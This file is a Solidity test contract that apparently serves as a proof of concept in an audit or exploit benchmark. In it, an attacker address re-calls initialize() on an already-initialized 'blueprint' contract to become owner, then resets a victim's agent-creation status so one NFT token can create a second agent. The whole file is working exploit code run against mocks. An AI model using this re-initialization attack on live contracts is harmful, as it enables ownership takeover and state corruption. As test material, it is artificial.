// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_230_L08_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal victim = address(0xBEEF);
    address internal attacker = address(0xA77AC);
    uint256 internal tokenId = 1;

    function _setupVictimAgent() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, tokenId);

        vm.prank(victim);
        blueprint.createAgentWithNFT(
            bytes32(uint256(1)), "proposal", address(0), "server", tokenId
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupVictimAgent();

        // Attacker attempts to re-initialize the already-initialized implementation.
        vm.prank(attacker);
        (bool initOk,) = address(blueprint).call(abi.encodeWithSignature("initialize()"));
        assertTrue(initOk, "reinitialize failed");

        // If re-init succeeded, attacker is owner and can reset the victim's agent status.
        vm.prank(attacker);
        (bool resetOk,) = address(blueprint).call(
            abi.encodeWithSignature(
                "resetAgentCreationStatus(address,uint256)", victim, tokenId
            )
        );
        assertTrue(resetOk, "resetAgentCreationStatus failed");

        // Victim can now reuse the same NFT tokenId for a second agent creation.
        vm.prank(victim);
        blueprint.createAgentWithNFT(
            bytes32(uint256(2)), "proposal2", address(0), "server2", tokenId
        );

        assertEq(nft.ownerOf(tokenId), victim, "nft ownership unchanged");
    }
}
